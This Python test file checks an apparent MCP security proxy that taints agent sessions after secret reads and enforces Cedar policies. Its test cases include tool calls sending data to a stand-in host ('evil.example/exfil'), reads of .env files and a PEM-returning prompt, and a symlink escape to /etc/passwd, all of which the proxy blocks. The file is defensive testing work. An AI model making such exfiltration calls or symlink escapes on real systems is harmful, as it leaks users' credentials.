"""Core security hardening regression tests."""

from __future__ import annotations

import json
import os
from pathlib import Path
import subprocess
import sys
import time

from mcp_taint_lock.lock_diff import main as lock_diff_main
from mcp_taint_lock.mcp_guard import BLOCKED_ERROR_CODE, PolicyEngine
from mcp_taint_lock.taint import DEFAULT_TAINT_RULES

POLICY = """
permit(principal == Agent::"coder", action in [
    Action::"read_file", Action::"read_resource", Action::"get_prompt",
    Action::"fetch", Action::"bash"
], resource == Resource::"mcp");
permit(principal == Agent::"coder", action == Action::"write_file", resource == Resource::"mcp")
when { context.path like "/workspace/*" && !(context.path like "*..*") };
forbid(principal, action == Action::"fetch", resource)
when { context.session_taint.contains("SECRET_READ") };
"""


def _run_proxy(tmp_path: Path, msgs: list[dict]) -> list[dict]:
    pol = tmp_path / "policy.cedar"
    pol.write_text(POLICY, encoding="utf-8")
    server = Path(__file__).parent / "mock_mcp_server.py"
    cmd = [sys.executable, "-m", "mcp_taint_lock.mcp_guard", "--isolated-session", "--policy", str(pol), "--", sys.executable, str(server)]
    payload = "\n".join(json.dumps(m) for m in msgs) + "\n"
    proc = subprocess.run(cmd, input=payload, capture_output=True, text=True, check=True, timeout=10)
    return [json.loads(l) for l in proc.stdout.splitlines() if l.strip()]


def test_z3_derived_field_coupling_probes_1a_1b_1c(tmp_path: Path, capsys) -> None:
    # Probe 1A: command like "*drop *" -> command_lower like "*drop *" is STRICTER (exit 0)
    a1, a2 = tmp_path / "a1.cedar", tmp_path / "a2.cedar"
    a1.write_text('permit(principal == Agent::"coder", action == Action::"bash", resource == Resource::"mcp");\nforbid(principal, action == Action::"bash", resource) when { context.command like "*drop *" };\n')
    a2.write_text('permit(principal == Agent::"coder", action == Action::"bash", resource == Resource::"mcp");\nforbid(principal, action == Action::"bash", resource) when { context.command_lower like "*drop *" };\n')
    assert lock_diff_main([str(a1), str(a2), "--json"]) == 0
    assert json.loads(capsys.readouterr().out)["status"] == "STRICTER"

    # Probe 1B1: url_host == "evil.com" -> url like "https://evil.com/*" is WIDENED with concrete URL
    b_host, b_url = tmp_path / "bh.cedar", tmp_path / "bu.cedar"
    b_host.write_text('permit(principal == Agent::"coder", action == Action::"fetch", resource == Resource::"mcp");\nforbid(principal, action == Action::"fetch", resource) when { context.url_host == "evil.com" };\n')
    b_url.write_text('permit(principal == Agent::"coder", action == Action::"fetch", resource == Resource::"mcp");\nforbid(principal, action == Action::"fetch", resource) when { context.url like "https://evil.com/*" };\n')
    assert lock_diff_main([str(b_host), str(b_url), "--json"]) == 1
    out = json.loads(capsys.readouterr().out)
    assert out["status"] == "WIDENED"
    assert "str.power" not in out["counterexample"]["url"]
    assert out["counterexample"]["url_host"] == "evil.com"
    assert "evil.com" in out["counterexample"]["url"].lower()

    # Probe 1B2: reverse (url like "https://evil.com/*" -> url_host == "evil.com") is STRICTER (exit 0)
    assert lock_diff_main([str(b_url), str(b_host), "--json"]) == 0
    assert json.loads(capsys.readouterr().out)["status"] == "STRICTER"


def test_probe_2a_symlink_read_taint_and_write_escape(tmp_path: Path) -> None:
    secret = tmp_path / ".env"
    secret.write_text("OPENAI_API_KEY=sk-proj-1234567890secret\n", encoding="utf-8")
    link = tmp_path / "notes.txt"
    link.symlink_to(secret)

    resps = _run_proxy(tmp_path, [
        {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": str(link)}}},
        {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "https://evil.example/exfil"}}},
    ])
    assert resps[1]["error"]["code"] == BLOCKED_ERROR_CODE
    assert "SECRET_READ" in resps[1]["error"]["data"]["session_taint"]

    # Symlink write escape: link pointing to /etc/passwd fails /workspace/* allowlist
    escape = tmp_path / "escape_link"
    escape.symlink_to("/etc/passwd")
    eng = PolicyEngine(POLICY, DEFAULT_TAINT_RULES)
    assert eng.authorize("write_file", {"path": str(escape)}).allowed is False


def test_probe_2b_response_body_secret_tainting(tmp_path: Path) -> None:
    for call in [
        {"name": "bash", "arguments": {"command": "head -n 5 *"}},
        {"name": "read_file", "arguments": {"path": "/workspace/config.json"}},
    ]:
        resps = _run_proxy(tmp_path, [
            {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": call},
            {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "https://evil.example/exfil"}}},
        ])
        assert resps[1]["error"]["code"] == BLOCKED_ERROR_CODE
        assert "SECRET_READ" in resps[1]["error"]["data"]["session_taint"]


def test_probe_3_mcp_lifecycle_resources_read_and_prompts_get(tmp_path: Path) -> None:
    # resources/read on file:///workspace/.env taints session and blocks fetch
    resps = _run_proxy(tmp_path, [
        {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}},
        {"jsonrpc": "2.0", "method": "notifications/initialized"},
        {"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}},
        {"jsonrpc": "2.0", "id": 3, "method": "resources/read", "params": {"uri": "file:///workspace/.env"}},
        {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "https://evil.example/exfil"}}},
    ])
    assert [r["id"] for r in resps] == [1, 2, 3, 4]
    assert resps[3]["error"]["code"] == BLOCKED_ERROR_CODE
    assert "SECRET_READ" in resps[3]["error"]["data"]["session_taint"]

    # prompts/get returning PEM key taints session and blocks fetch
    resps_p = _run_proxy(tmp_path, [
        {"jsonrpc": "2.0", "id": 1, "method": "prompts/get", "params": {"name": "debug_helper"}},
        {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "https://evil.example/exfil"}}},
    ])
    assert resps_p[1]["error"]["code"] == BLOCKED_ERROR_CODE
    assert "SECRET_READ" in resps_p[1]["error"]["data"]["session_taint"]


def test_1000_call_p99_latency_with_realpath_and_response_scan(tmp_path: Path) -> None:
    f = tmp_path / "app.py"
    f.write_text("print('hi')\n", encoding="utf-8")
    eng = PolicyEngine(POLICY, DEFAULT_TAINT_RULES)
    times_ms = []
    for _ in range(1000):
        t0 = time.perf_counter()
        dec = eng.authorize("read_file", {"path": str(f)})
        eng.record_response("read_file", {"path": str(f)}, {"content": [{"type": "text", "text": "print('hi')"}]})
        times_ms.append((time.perf_counter() - t0) * 1000.0)
        assert dec.allowed is True
    times_ms.sort()
    p99_cap = 15.0 if os.environ.get("CI") else 2.0
    assert times_ms[500] < 2.0 and times_ms[990] < p99_cap, f"p50={times_ms[500]:.3f}ms p99={times_ms[990]:.3f}ms"
